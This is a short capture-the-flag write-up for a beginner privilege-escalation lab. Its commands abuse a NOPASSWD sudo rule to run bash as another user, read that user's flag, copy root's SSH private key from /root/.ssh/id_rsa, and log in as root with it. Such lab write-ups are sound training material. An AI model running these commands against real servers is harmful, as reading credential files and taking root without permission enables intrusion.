# Privilege Escalation

1. SSH into the server above with the provided credentials, and use the '-p xxxxxx' to specify the port shown above. Once you login, try to find a way to move to 'user2', to get the flag in '`/home/user2/flag.txt`'.

After connecting via SSH, I executed `sudo -l` to find which commands I can execute.

```bash
user1@ng-2130337-gettingstartedprivesc-qjklf-79b9f78bcf-sz47k:~$ sudo -l
...
User user1 may run the following commands on ng-2130337-gettingstartedprivesc-qjklf-79b9f78bcf-sz47k:
    (user2 : user2) NOPASSWD: /bin/bash
```

Checking on GTFObins, one of the commands that align with my purpose is File Reading. In this case, it can be done in bash even without privileges by just executing:

```bash
bash -c '<command>'
```

Another useful input for this is written in the module, where we can use sudo, and indicate the user through the `-u` flag:

```bash
user1@ng-2130337-gettingstartedprivesc-qjklf-79b9f78bcf-sz47k:~$ sudo bash -u user2 -c 'cat ../user2/flag.txt'
```

---

2. Once you gain access to 'user2', try to find a way to escalate your privileges to root, to get the flag in '`/root/flag.txt`'.

We can further exploit this to reveal the private RSA key that will be used in connecting to the target as root (privilege escalation).

```bash
user1@ng-2130337-gettingstartedprivesc-qjklf-79b9f78bcf-sz47k:~$ sudo -u user2 bash -c 'cat /root/.ssh/id_rsa'
```

Following the steps in the module, I saved the private RSA key to my machine, and updated its privileges.

```bash
chmod 600 id_rsa
```

Then, I connected to the target as root.

```bash
ssh root@<ip-add> -p xxxxx -i id_rsa
```

```bash
root@ng-2130337-gettingstartedprivesc-qjklf-79b9f78bcf-sz47k:~# ls -l
total 4
-rw-------. 1 root root 33 Feb 12  2021 flag.txt
root@ng-2130337-gettingstartedprivesc-qjklf-79b9f78bcf-sz47k:~# cat flag.txt
```